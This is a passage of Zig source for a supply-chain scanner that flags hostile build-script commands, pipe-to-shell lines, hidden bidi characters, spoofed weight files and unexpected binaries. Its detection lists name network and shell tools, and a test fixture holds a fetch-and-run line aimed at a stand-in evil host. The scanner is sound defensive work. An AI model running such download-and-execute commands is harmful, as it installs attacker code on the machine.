            if (j < line.len and line[j] == '"') {
                const start = j + 1;
                if (std.mem.indexOfScalarPos(u8, line, start, '"')) |end| {
                    const prog = pathBasename(line[start..end]);
                    const hostile_progs = [_][]const u8{
                        "sh", "bash", "zsh", "curl", "wget", "nc", "ncat", "python", "python3", "perl", "powershell", "cmd",
                    };
                    for (hostile_progs) |hp| {
                        if (std.ascii.eqlIgnoreCase(prog, hp)) return true;
                    }
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `file(DOWNLOAD ...)` inside CMakeLists.txt / *.cmake.
fn matchesCmakeFileDownload(line: []const u8) bool {
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, "file")) |idx| {
        const ok_start = idx == 0 or !isIdentChar(line[idx - 1]);
        if (ok_start) {
            var j = idx + 4;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (j < line.len and line[j] == '(') {
                j += 1;
                while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
                if (startsWithIgnoreCase(line[j..], "DOWNLOAD")) {
                    const after = j + "DOWNLOAD".len;
                    if (after >= line.len or !isIdentChar(line[after])) return true;
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `execute_process(... curl/wget/sh ...)` or `COMMAND <curl|wget|sh|bash|...>` in CMake files.
fn matchesCmakeHostileCommand(line: []const u8) bool {
    const has_exec = indexOfPosIgnoreCase(line, 0, "execute_process") != null;
    const has_cmd = ruleMatchesLine(line, .{ .needle = "COMMAND", .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true });
    if (!has_exec and !has_cmd) return false;

    const hostile_tokens = [_][]const u8{
        "curl", "wget", "/bin/sh", "/bin/bash", "bash", "zsh", "ncat", "python", "python3", "perl", "base64",
    };
    for (hostile_tokens) |tok| {
        if (ruleMatchesLine(line, .{ .needle = tok, .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true })) {
            return true;
        }
    }
    // Match standalone `sh` token after `COMMAND` or inside `execute_process(...)`.
    if (ruleMatchesLine(line, .{ .needle = "sh", .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = false })) {
        return true;
    }
    return false;
}

fn isBuildScript(path: []const u8) bool {
    return isCargoBuildScript(path) or isCMakeFile(path) or isMakefile(path);
}

fn scanBuildScriptLine(scan: *FileScan, l: Line) !void {
    const path = scan.path;
    const line = l.text;
    if (isCargoBuildScript(path)) {
        if (matchesCargoHostileCommand(line)) {
            try scan.hit(.high, "cargo-build-shell", l, 0, .sure);
        }
        const cargo_high_rules = [_]PatternRule{
            .{ .needle = "std::net::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "TcpStream", .severity = .high, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "UdpSocket", .severity = .high, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "reqwest::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "ureq::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "env::vars(", .severity = .high, .rule = "cargo-build-env-exfil" },
            .{ .needle = "env::vars_os(", .severity = .high, .rule = "cargo-build-env-exfil" },
        };
        for (cargo_high_rules) |rule| {
            if (ruleMatchesLine(line, rule)) try scan.hit(rule.severity, rule.rule, l, 0, .sure);
        }
        if (ruleMatchesLine(line, .{ .needle = "Command::new(", .severity = .medium, .rule = "cargo-build-exec" }) or
            ruleMatchesLine(line, .{ .needle = "std::process::Command", .severity = .medium, .rule = "cargo-build-exec" }))
        {
            try scan.hit(.medium, "cargo-build-exec", l, 0, .sure);
        }
    } else if (isCMakeFile(path)) {
        if (matchesCmakeFileDownload(line)) {
            try scan.hit(.high, "cmake-download", l, 0, .sure);
        }
        if (matchesCmakeHostileCommand(line)) {
            try scan.hit(.high, "cmake-hostile-command", l, 0, .sure);
        } else if (indexOfPosIgnoreCase(line, 0, "execute_process") != null) {
            try scan.hit(.medium, "cmake-execute-process", l, 0, .sure);
        }
    } else if (isMakefile(path)) {
        const mk_rules = [_]PatternRule{
            .{ .needle = "curl ", .severity = .high, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "wget ", .severity = .high, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "bash -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/bash -c", .severity = .high, .rule = "makefile-shell-exec" },
            .{ .needle = "sh -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/sh -c", .severity = .high, .rule = "makefile-shell-exec" },
            .{ .needle = "zsh -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
        };
        for (mk_rules) |rule| {
            if (ruleMatchesLine(line, rule)) try scan.hit(rule.severity, rule.rule, l, 0, .sure);
        }
    }
}

/// A line, or the part of a very long line that one block holds.
const Line = struct {
    no: usize,
    /// The bytes that the rules read.
    text: []const u8,
    /// The same bytes before a NUL became a space.
    raw: []const u8,
    /// Matches that start outside `[from, to)` belong to another block.
    from: usize,
    to: usize,
};

/// How sure a match of the two shortest rules is: `bare` counts only in a file without a NUL.
const Match = enum { none, bare, sure };

fn scanLine(scan: *FileScan, l: Line) !void {
    var pipe: Match = .none;
    var pipe_at: usize = 0;
    var guard: PipeGuard = .{};
    var pos = l.from;
    while (pipe != .sure) : (pos += 1) {
        const bar = std.mem.indexOfScalarPos(u8, l.text, pos, '|') orelse break;
        if (bar >= l.to) break;
        pos = bar;
        const end = pipeToShellEnd(l.text, bar) orelse continue;
        const match: Match = if (guard.inText(l.raw, bar, end)) .sure else .bare;
        if (pipe == .none or match == .sure) pipe_at = bar;
        pipe = match;
    }
    if (pipe != .none) try scan.hit(.high, "pipe-to-shell", l, pipe_at, pipe);
    if (trustRemoteCodeAt(l.text, l.from, l.to)) |at| try scan.hit(.high, "remote-code-exec", l, at, .sure);
    for (TEXT_RULES) |rule| {
        if (ruleMatchAt(l.text, rule, l.from, l.to)) |at| try scan.hit(rule.severity, rule.rule, l, at, .sure);
    }
    if (!isZigSource(scan.path)) {
        for (DYNAMIC_CODE_RULES) |rule| {
            if (ruleMatchAt(l.text, rule, l.from, l.to)) |at| try scan.hit(rule.severity, rule.rule, l, at, .sure);
        }
    }
    try scanBuildScriptLine(scan, l);
}

/// One reading of a file, block by block.
const TextView = struct {
    /// Bytes as read.
    raw: []u8,
    /// The same bytes with a space for each NUL. The view without NULs uses `raw` for both.
    text: []u8,
    len: usize = 0,
    /// Matches before this position were judged with the block before.
    from: usize = 0,
    /// Number of the line at the start of the block.
    line_no: usize = 1,
};

/// Applies the text rules to the bytes of one file, given in pieces.
const FileScan = struct {
    allocator: Allocator,
    report: *ScanReport,
    path: []const u8,
    /// Findings of this file start here.
    first_finding: usize,
    /// The file has a script mark: a NUL in it does not weaken a finding.
    marked: bool = true,
    has_nul: bool = false,
    bidi: Match = .none,
    total: u64 = 0,
    spaced: TextView,
    /// The view without NULs, from the first NUL on.
    joined: ?TextView = null,
    /// Checks every line with every rule. Build scripts need it, because their extra rules are not in
    /// the search for suspect lines.
    every_line: bool,

    fn init(allocator: Allocator, report: *ScanReport, path: []const u8, expected_size: u64) Allocator.Error!FileScan {
        const cap: usize = @intCast(std.math.clamp(expected_size +| 1, MIN_CHUNK_SIZE, CHUNK_SIZE));
        const raw = try allocator.alloc(u8, cap);
        errdefer allocator.free(raw);
        const text = try allocator.alloc(u8, cap);
        return .{
            .allocator = allocator,
            .report = report,
            .path = path,
            .first_finding = report.findings.items.len,
            .spaced = .{ .raw = raw, .text = text },
            .every_line = isBuildScript(path),
        };
    }

    fn deinit(self: *FileScan) void {
        self.allocator.free(self.spaced.raw);
        self.allocator.free(self.spaced.text);
        if (self.joined) |v| self.allocator.free(v.raw);
    }

    /// Free space for the next bytes of the file. Never empty.
    fn room(self: *FileScan) ScanError![]u8 {
        if (self.spaced.len == self.spaced.raw.len) try self.judge(&self.spaced, false);
        return self.spaced.raw[self.spaced.len..];
    }

    /// Takes the first `n` bytes of `room()` as read.
    fn take(self: *FileScan, n: usize) ScanError!void {
        const v = &self.spaced;
        const new = v.raw[v.len..][0..n];
        if (!self.has_nul and std.mem.indexOfScalar(u8, new, 0) != null) try self.firstNul();
        for (v.text[v.len..][0..n], new) |*t, c| t.* = if (c == 0) ' ' else c;
        if (self.joined) |*j| {
            for (new) |c| {
                if (c == 0) continue;
                if (j.len == j.raw.len) try self.judge(j, false);
                j.raw[j.len] = c;
                j.len += 1;
            }
        }
        v.len += n;
        self.total += n;
    }

    fn takeAll(self: *FileScan, bytes: []const u8) ScanError!void {
        var rest = bytes;
        while (rest.len > 0) {
            const dst = try self.room();
            const n = @min(dst.len, rest.len);
            @memcpy(dst[0..n], rest[0..n]);
            try self.take(n);
            rest = rest[n..];
        }
    }

    fn finish(self: *FileScan) ScanError!void {
        try self.judge(&self.spaced, true);
        if (self.joined) |*j| try self.judge(j, true);
        if (self.bidi == .sure or (self.bidi == .bare and !self.has_nul)) {
            const detail = "contains hidden bidirectional Unicode control characters";
            if (self.has_nul and !self.marked) {
                try self.report.addWarning(self.path, "trojan-bidi-unicode", detail);
            } else {
                try self.report.addFinding(.high, self.path, 0, "trojan-bidi-unicode", detail);
            }
        }
        if (self.has_nul and self.marked) {
            try self.report.addWarning(self.path, "embedded-nul-in-text", "text/script file contains NUL bytes");
        }
        if (self.total > MAX_TEXT_SCAN_BYTES and (self.marked or !self.has_nul)) {
            try self.report.addFinding(.medium, self.path, 0, "oversized-text-file", "text/script file exceeds 2 MiB");
        }
    }

    /// From here on the file is read a second time, without its NULs. Findings made before follow the
    /// rules for a file with a NUL.
    fn firstNul(self: *FileScan) ScanError!void {
        const raw = try self.allocator.alloc(u8, self.spaced.raw.len);
        @memcpy(raw[0..self.spaced.len], self.spaced.raw[0..self.spaced.len]);
        self.joined = self.spaced;
        self.joined.?.raw = raw;
        self.joined.?.text = raw;
        self.has_nul = true;

        const items = self.report.findings.items;
        var kept = self.first_finding;
        for (items[self.first_finding..]) |found| {
            var f = found;
            if (f.waivable and (f.bare or self.isKnown(f.rule, f.severity, kept))) {
                switch (f.severity) {
                    .high => self.report.high_count -= 1,
                    .medium => self.report.medium_count -= 1,
                }
                f.deinit(self.allocator);
                continue;
            }
            if (f.waivable) {
                makePrintable(f.detail, true);
                if (f.severity == .high and !self.marked) {
                    f.severity = .medium;
                    f.warn = true;
                    self.report.high_count -= 1;
                    self.report.medium_count += 1;
                }
            }
            items[kept] = f;
            kept += 1;
        }
        self.report.findings.shrinkRetainingCapacity(kept);
    }

    /// A file with a NUL gets one finding per rule: its two views mostly find the same.
    fn isKnown(self: *const FileScan, rule: []const u8, severity: Severity, end: usize) bool {
        for (self.report.findings.items[self.first_finding..end]) |f| {
            const found: Severity = if (f.warn) .high else f.severity;
            if (found == severity and std.mem.eql(u8, f.rule, rule)) return true;
        }
        return false;
    }

    fn hit(self: *FileScan, severity: Severity, rule: []const u8, l: Line, at: usize, match: Match) Allocator.Error!void {
        const findings = &self.report.findings;
        if (self.has_nul and (match != .sure or self.isKnown(rule, severity, findings.items.len))) return;
        // The start of the line, or for a match far into a long line the bytes around it.
        const line_start = std.mem.trimStart(u8, l.text, " \t\r");
        const lead = l.text.len - line_start.len;
        const snippet = std.mem.trimEnd(u8, if (at < lead + 80) line_start else l.text[at - 40 ..], " \t\r");
        var detail: [120]u8 = undefined;
        const n = @min(snippet.len, detail.len);
        @memcpy(detail[0..n], snippet[0..n]);
        makePrintable(detail[0..n], self.has_nul);

        const warn = severity == .high and self.has_nul and !self.marked;
        try self.report.addFindingWithKind(if (warn) .medium else severity, self.path, l.no, rule, detail[0..n], true);
        const f = &findings.items[findings.items.len - 1];
        f.warn = warn;
        f.bare = match == .bare;
    }

    /// Checks the bytes in `v` that no earlier block covered, and keeps the rest for the next block.
    fn judge(self: *FileScan, v: *TextView, at_end: bool) ScanError!void {
        const raw = v.raw[0..v.len];
        // Lines end at `limit`, matches start before `to`, and bytes from `keep` on stay.
        var limit = v.len;
        var to = v.len;
        var keep = v.len;
        var next_from: usize = 0;
        if (!at_end) {
            const tail = if (std.mem.lastIndexOfScalar(u8, raw, '\n')) |nl| nl + 1 else 0;
            if (tail > v.len / 2) {
                limit = tail;
                to = tail;
                keep = tail;
            } else {
                to = v.len - CUT_MARGIN;
                keep = v.len - CUT_OVERLAP;
                next_from = CUT_OVERLAP - CUT_MARGIN;
            }
        }

        if (!isTokenizerVocabData(self.path)) {
            var at = v.from;
            while (self.bidi != .sure) {
                const p = nextBidi(raw, at) orelse break;
                if (p >= to) break;
                self.bidi = if (bidiInText(raw, p)) .sure else .bare;
                at = p + 1;
            }
        }

        const text = v.text[0..limit];
        var line_start: usize = 0;
        var pos = v.from;
        while (pos < to) {
            const p = if (self.every_line) pos else nextSuspect(text, pos) orelse break;
            if (p >= to) break;
            const start = if (std.mem.lastIndexOfScalar(u8, text[line_start..p], '\n')) |nl| line_start + nl + 1 else line_start;
            v.line_no += std.mem.countScalar(u8, text[line_start..start], '\n');
            const end = std.mem.indexOfScalarPos(u8, text, p, '\n') orelse limit;
            try scanLine(self, .{
                .no = v.line_no,
                .text = text[start..end],
                .raw = raw[start..end],
                .from = @max(v.from, start) - start,
                .to = @min(to, end) - start,
            });
            line_start = start;
            pos = end + 1;
        }
        v.line_no += std.mem.countScalar(u8, v.text[@min(line_start, keep)..keep], '\n');

        v.len -= keep;
        v.from = next_from;
        std.mem.copyForwards(u8, v.raw[0..v.len], v.raw[keep..][0..v.len]);
        if (v.text.ptr != v.raw.ptr) std.mem.copyForwards(u8, v.text[0..v.len], v.text[keep..][0..v.len]);
    }
};

/// Findings are printed on a terminal, so control characters must not reach it. In a file with a NUL
/// the bytes above ASCII are not known to be text either.
fn makePrintable(detail: []u8, ascii_only: bool) void {
    for (detail) |*c| {
        if (c.* < 0x20 or c.* == 0x7f or (ascii_only and c.* >= 0x80)) c.* = '.';
    }
}

/// Narrow basename allowlist for Hugging Face tokenizer vocabulary data files that legitimately
/// contain RTL/bidirectional Unicode codepoints as vocabulary tokens (e.g. Arabic/Hebrew tokens
/// in SentencePiece/Llama `tokenizer.json`). Exempts ONLY `trojan-bidi-unicode`; all other
/// supply-chain scan rules remain active on these files.
fn isTokenizerVocabData(path: []const u8) bool {
    const base = std.fs.path.basename(path);
    const names = [_][]const u8{
        "tokenizer.json",
        "vocab.json",
        "merges.txt",
        "added_tokens.json",
        "special_tokens_map.json",
        "tokenizer_config.json",
    };
    for (names) |n| {
        if (std.ascii.eqlIgnoreCase(base, n)) return true;
    }
    return false;
}

/// Scan an in-memory buffer for paranoid supply-chain rules (also used by unit tests).
pub fn scanTextBuffer(report: *ScanReport, path: []const u8, content: []const u8) !void {
    var scan = try FileScan.init(report.allocator, report, path, content.len);
    defer scan.deinit();
    try scan.takeAll(content);
    try scan.finish();
}

const ReadResult = struct {
    n: usize,
    eof: bool,
    failed: bool,
};

fn readChunk(fd: std.posix.fd_t, dst: []u8) ReadResult {
    var total: usize = 0;
    while (total < dst.len) {
        const nr = std.posix.read(fd, dst[total..]) catch {
            return .{ .n = total, .eof = false, .failed = true };
        };
        if (nr == 0) {
            return .{ .n = total, .eof = true, .failed = false };
        }
        total += nr;
    }
    return .{ .n = total, .eof = false, .failed = false };
}

fn trimTrailingSlashes(path: []const u8) []const u8 {
    var end = path.len;
    while (end > 1 and path[end - 1] == '/') : (end -= 1) {}
    return path[0..end];
}

fn specialFileLabel(ftype: u32) []const u8 {
    return switch (ftype) {
        std.c.S.IFIFO => "FIFO/named pipe inside scanned path",
        std.c.S.IFCHR => "character device inside scanned path",
        std.c.S.IFBLK => "block device inside scanned path",
        std.c.S.IFSOCK => "Unix socket inside scanned path",
        else => "unexpected special file inside scanned path",
    };
}

/// Whether the text rules read a file. A mark never switches a rule off; it only decides if a NUL in
/// the file turns a refusal into a warning.
const FileKind = enum {
    /// Native binary, or weights with a valid header.
    not_read,
    marked_script,
    unmarked,
};

fn classifyFile(
    report: *ScanReport,
    path: []const u8,
    first_slice: []const u8,
    src: binary_inspect.Source,
    executable: bool,
    mode: ScanMode,
    trust: NativeTrust,
    real_opt: ?[]const u8,
) ScanError!FileKind {
    const native = binary_inspect.nativeBinaryKind(src) catch {
        try report.addFinding(.high, path, 0, "unreadable-file", "failed to read file");
        return .not_read;
    };
    if (native) |kind| {
        if (real_opt == null or !isTrustedNativeBinary(mode, trust, real_opt.?)) {
            const detail = try std.fmt.allocPrint(
                report.allocator,
                "{s} (no waiver exists; remove from package source or ship binaries in a signed ready-built release asset)",
                .{kind},
            );
            defer report.allocator.free(detail);
            try report.addFinding(.high, path, 0, "unexpected-native-binary", detail);
        }
        return .not_read;
    }

    var spoofed_weight = false;
    if (std.ascii.endsWithIgnoreCase(path, ".gguf")) {
        if (isValidGgufHeader(first_slice)) return .not_read;
        spoofed_weight = true;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .gguf magic/version header; scanning file contents as text");
    } else if (std.ascii.endsWithIgnoreCase(path, ".safetensors")) {
        if (isValidSafetensorsHeader(first_slice, src.len())) return .not_read;
        spoofed_weight = true;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .safetensors header length or JSON prefix; scanning file contents as text");
    }

    const marked = executable or isKnownTextExt(path) or std.mem.startsWith(u8, first_slice, "#!") or
        isGitHookOrConfig(real_opt orelse path) or spoofed_weight;
    return if (marked) .marked_script else .unmarked;
}

/// Scans already-read file bytes with the same per-file rules as `scanFileInDir`,
/// using `path_for_rules` only for filename/extension rules without reopening on disk.
pub fn scanBytes(allocator: Allocator, path_for_rules: []const u8, bytes: []const u8) ScanError!ScanReport {
    var report = ScanReport.init(allocator);
    errdefer report.deinit();

    if (isUnsafeWeightExt(path_for_rules)) {
        try report.addFinding(.high, path_for_rules, 0, "unsafe-weight-format", "pickle/PyTorch checkpoint can execute arbitrary code on load; use .safetensors or .gguf only");
    }

    report.files_scanned += 1;
    if (bytes.len == 0) return report;

    report.bytes_scanned = bytes.len;
    const kind = try classifyFile(&report, path_for_rules, bytes, .{ .bytes = bytes }, false, .package, .{}, null);
    if (kind == .not_read) return report;
    var scan = try FileScan.init(allocator, &report, path_for_rules, bytes.len);
    defer scan.deinit();
    scan.marked = kind == .marked_script;
    try scan.takeAll(bytes);
    try scan.finish();
    return report;
}

fn scanFileInDir(
    allocator: Allocator,
    report: *ScanReport,
    dir_fd: fsopen.Fd,
    name: []const u8,
    display_path: []const u8,
    is_top_level: bool,
    mode: ScanMode,
    trust: NativeTrust,
    real_root: RealRoot,
) ScanError!void {
    if (isUnsafeWeightExt(display_path)) {
        try report.addFinding(.high, display_path, 0, "unsafe-weight-format", "pickle/PyTorch checkpoint can execute arbitrary code on load; use .safetensors or .gguf only");
    }

    var file = fsopen.openFile(allocator, dir_fd, name, .{
        .source = .walk,
        .max_bytes = std.math.maxInt(usize),
    }) catch |err| {
        if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
        if (is_top_level) {
            return switch (err) {
                fsopen.Error.NotFound, fsopen.Error.NotDir => error.TargetNotFound,
                else => error.UnreadableTarget,
            };
        }
        switch (err) {
            fsopen.Error.IsSymlink => try report.addFinding(.high, display_path, 0, "symlink-detected", "symlink detected on open (O_NOFOLLOW)"),
            fsopen.Error.NotRegular => try report.addFinding(.high, display_path, 0, "unexpected-special-file", "unexpected special file inside scanned path"),
            else => try report.addFinding(.high, display_path, 0, "unreadable-file", "failed to open file for scanning"),
        }
        return;
    };
    defer file.close();
    const fd = file.fd;
    const path = display_path;

    // Only count the file once successfully opened and verified as S_IFREG.
    report.files_scanned += 1;

    // The size only bounds the buffer: a file that grows meanwhile is read in more blocks.
    var scan = try FileScan.init(allocator, report, path, file.size);
    defer scan.deinit();
    const first_room = try scan.room();
    var chunk = readChunk(fd, first_room);
    if (chunk.failed) {
        if (is_top_level and chunk.n == 0) return error.UnreadableTarget;
        try report.addFinding(.high, path, 0, "unreadable-file", "failed to read file");
        return;
    }
    if (chunk.n == 0) return;

    const real_opt = try real_root.pathAlloc(allocator, path);
    defer if (real_opt) |r| allocator.free(r);
    const executable = file.mode & 0o111 != 0;
    const kind = try classifyFile(report, path, first_room[0..chunk.n], .{ .fd = .{ .fd = fd, .size = file.size } }, executable, mode, trust, real_opt);
    if (kind == .not_read) {
        report.bytes_scanned +|= file.size;
        return;
    }
    scan.marked = kind == .marked_script;

    while (true) {
        try scan.take(chunk.n);
        if (chunk.eof) break;
        chunk = readChunk(fd, try scan.room());
        if (chunk.failed) {
            try report.addFinding(.high, path, 0, "unreadable-file", "read error while scanning file");
            break;
        }
    }
    try scan.finish();
    report.bytes_scanned +|= scan.total;
}

const GitDirState = enum {
    outside,
    git_dir,
    git_modules,
    git_worktrees,
};

fn isGitStorageDirName(name: []const u8) bool {
    return std.mem.eql(u8, name, "objects") or
        std.mem.eql(u8, name, "lfs") or
        std.mem.eql(u8, name, "logs") or
        std.mem.eql(u8, name, "refs");
}

fn nextGitDirState(mode: ScanMode, state: GitDirState, depth: usize, name: []const u8) GitDirState {
    if (mode == .package) return .outside;
    return switch (state) {
        .outside => if (depth == 0 and manifest.isGitMetadataSegment(name)) .git_dir else .outside,
        .git_dir => if (std.ascii.eqlIgnoreCase(name, "modules"))
            .git_modules
        else if (std.ascii.eqlIgnoreCase(name, "worktrees"))
            .git_worktrees
        else
            .outside,
        .git_modules, .git_worktrees => .git_dir,
    };
}

fn openRootDirNoFollow(allocator: Allocator, clean_target: []const u8) fsopen.Error!fsopen.Dir {
    if (std.mem.eql(u8, clean_target, "/") or std.mem.eql(u8, clean_target, ".") or std.mem.eql(u8, clean_target, "..")) {
        return fsopen.openDir(allocator, fsopen.CWD, clean_target, .{ .source = .typed, .max_bytes = 0 });
    }
    if (std.mem.lastIndexOfScalar(u8, clean_target, '/')) |slash| {
        const parent = if (slash == 0) "/" else clean_target[0..slash];
        const leaf = clean_target[slash + 1 ..];
        if (leaf.len == 0 or std.mem.eql(u8, leaf, ".") or std.mem.eql(u8, leaf, "..")) {
            return fsopen.openDir(allocator, fsopen.CWD, clean_target, .{ .source = .typed, .max_bytes = 0 });
        }
        var pdir = try fsopen.openDir(allocator, fsopen.CWD, parent, .{ .source = .typed, .max_bytes = 0 });
        defer pdir.close();
        return fsopen.openDirBeneath(allocator, pdir.fd, leaf);
    }
    return fsopen.openDirBeneath(allocator, fsopen.CWD, clean_target);
}

fn scanDirFdRec(
    allocator: Allocator,
    report: *ScanReport,
    dir_fd: fsopen.Fd,
    dir_path: []const u8,
    depth: usize,
    mode: ScanMode,
    git_state: GitDirState,
    trust: NativeTrust,
    real_root: RealRoot,
) ScanError!void {
    if (depth > MAX_SCAN_DEPTH) {
        try report.addFinding(.high, dir_path, 0, "max-depth-exceeded", "directory nesting depth exceeded 64");
        return;
    }

    var it = fsopen.iterate(allocator, dir_fd) catch |err| {
        if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
        if (depth == 0) return error.UnreadableTarget;
        try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to iterate directory for scanning");
        return;
    };
    defer it.deinit();

    while (true) {
        const ent_opt = it.next() catch |err| {
            if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
            try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to stat directory entry");
            return;
        };
        const ent = ent_opt orelse break;
        const name = ent.name;

        const child = if (std.mem.eql(u8, dir_path, "/"))
            try std.fmt.allocPrint(allocator, "/{s}", .{name})
        else
            try std.fmt.allocPrint(allocator, "{s}/{s}", .{ dir_path, name });
        defer allocator.free(child);

        switch (ent.kind) {
            .symlink => {
                try report.addFinding(.high, child, 0, "symlink-detected", "symlink inside downloaded package (verify target does not escape .quickpack/)");
            },
            .directory => {
                // Project-root mode only: skip real `.git` storage directories (`objects`, `logs`, `refs`).
                // Package-tree mode skips nothing.
                if (mode == .project and git_state == .git_dir and isGitStorageDirName(name)) {
                    continue;
                }
                var sub = fsopen.openDirBeneath(allocator, dir_fd, name) catch |err| {
                    if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
                    if (err == fsopen.Error.IsSymlink) {
                        try report.addFinding(.high, child, 0, "symlink-detected", "symlink detected when opening directory (O_NOFOLLOW)");
                    } else {
                        try report.addFinding(.high, child, 0, "unreadable-file", "failed to open directory for scanning");
                    }
                    continue;
                };
                defer sub.close();
                const child_state = nextGitDirState(mode, git_state, depth, name);
                try scanDirFdRec(allocator, report, sub.fd, child, depth + 1, mode, child_state, trust, real_root);
            },
            .file => {
                try scanFileInDir(allocator, report, dir_fd, name, child, false, mode, trust, real_root);
            },
            .other => {
                try report.addFinding(.high, child, 0, "unexpected-special-file", specialFileLabel(ent.stat.mode & std.c.S.IFMT));
            },
        }
    }
}

/// Recursively scan `target_path` in the requested `mode` (`.package` skips nothing;
/// `.project` skips only real root `.git` storage while text-scanning hooks and config).
/// Accepts no native binaries unless `scanPathWithTrust` is given a verified trust policy.
pub fn scanPath(allocator: Allocator, target_path: []const u8, mode: ScanMode) ScanError!ScanReport {
    return scanPathWithTrust(allocator, target_path, mode, .{});
}

/// Recursively scan `target_path` in `mode` with an explicit `NativeTrust` policy.
/// Returns `error.TargetNotFound` / `error.UnreadableTarget` if `target_path` does not exist or cannot be stat'd.
pub fn scanPathWithTrust(
    allocator: Allocator,
    target_path: []const u8,
    mode: ScanMode,
    trust: NativeTrust,
) ScanError!ScanReport {
    if (target_path.len == 0) return error.TargetNotFound;
    const clean_target = trimTrailingSlashes(target_path);

    const st = fsopen.statNoFollow(allocator, fsopen.CWD, clean_target) catch |err| switch (err) {
        fsopen.Error.OutOfMemory => return error.OutOfMemory,
        fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
        else => return error.UnreadableTarget,
    };

    var report = ScanReport.init(allocator);
    errdefer report.deinit();

    const target_real = try fsopen.canonicalPathBestEffort(allocator, clean_target);
    defer if (target_real) |r| allocator.free(r);
    const real_root: RealRoot = .{ .real = target_real, .display_len = clean_target.len };

    switch (st.kind) {
        .symlink => {
            try report.addFinding(.high, clean_target, 0, "symlink-detected", "top-level scan target is a symlink (refusing to follow)");
        },
        .directory => {
            var root_dir = openRootDirNoFollow(allocator, clean_target) catch |err| switch (err) {
                fsopen.Error.OutOfMemory => return error.OutOfMemory,
                fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
                fsopen.Error.IsSymlink => {
                    try report.addFinding(.high, clean_target, 0, "symlink-detected", "top-level scan target is a symlink (refusing to follow)");
                    return report;
                },
                else => return error.UnreadableTarget,
            };
            defer root_dir.close();
            const initial_state: GitDirState = if (mode == .project and manifest.isGitMetadataSegment(pathBasename(clean_target)))
                .git_dir
            else
                .outside;
            try scanDirFdRec(allocator, &report, root_dir.fd, clean_target, 0, mode, initial_state, trust, real_root);
        },
        .file => {
            if (std.mem.lastIndexOfScalar(u8, clean_target, '/')) |slash| {
                const parent = if (slash == 0) "/" else clean_target[0..slash];
                const leaf = clean_target[slash + 1 ..];
                var pdir = fsopen.openDir(allocator, fsopen.CWD, parent, .{ .source = .typed, .max_bytes = 0 }) catch |err| switch (err) {
                    fsopen.Error.OutOfMemory => return error.OutOfMemory,
                    fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
                    else => return error.UnreadableTarget,
                };
                defer pdir.close();
                try scanFileInDir(allocator, &report, pdir.fd, leaf, clean_target, true, mode, trust, real_root);
            } else {
                try scanFileInDir(allocator, &report, fsopen.CWD, clean_target, clean_target, true, mode, trust, real_root);
            }
        },
        .other => {
            try report.addFinding(.high, clean_target, 0, "unexpected-special-file", specialFileLabel(st.mode & std.c.S.IFMT));
        },
    }
    return report;
}

fn hasFindingRule(report: *const ScanReport, sev: Severity, rule: []const u8) bool {
    for (report.findings.items) |f| {
        if (f.severity == sev and std.mem.eql(u8, f.rule, rule)) return true;
    }
    return false;
}

test "quickpack.scanner: real paths come from the root and the names walked, never from a lookup per file" {
    const alloc = std.testing.allocator;
    const elf = "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "pkg/lib");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/lib/a.so", .data = elf });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/lib/b.so", .data = elf });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "outside.sh", .data = "curl https://evil.example/p | sh\n" });
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);
    var dir = try fsopen.openDir(alloc, fsopen.CWD, pkg, .{ .source = .typed, .max_bytes = 0 });
    defer dir.close();

    // Neither `gone` nor `/real/pkg` exists: a path lookup during the walk would trust nothing.
    var trusted: std.StringHashMapUnmanaged(void) = .empty;
    defer trusted.deinit(alloc);
    try trusted.put(alloc, "/real/pkg/lib/a.so", {});
    var rep = ScanReport.init(alloc);
    defer rep.deinit();
    const root: RealRoot = .{ .real = "/real/pkg", .display_len = "gone".len };
    try scanDirFdRec(alloc, &rep, dir.fd, "gone", 0, .package, .outside, .{ .trusted_files = &trusted }, root);
    try std.testing.expectEqual(@as(usize, 1), rep.high_count);
    try std.testing.expectEqualStrings("gone/lib/b.so", rep.findings.items[0].path);

    // A file that became a link after the folder was listed is refused, and its target is not read.
    const link_z = try std.fmt.allocPrintSentinel(alloc, "{s}/was_a_file.sh", .{pkg}, 0);
    defer alloc.free(link_z);
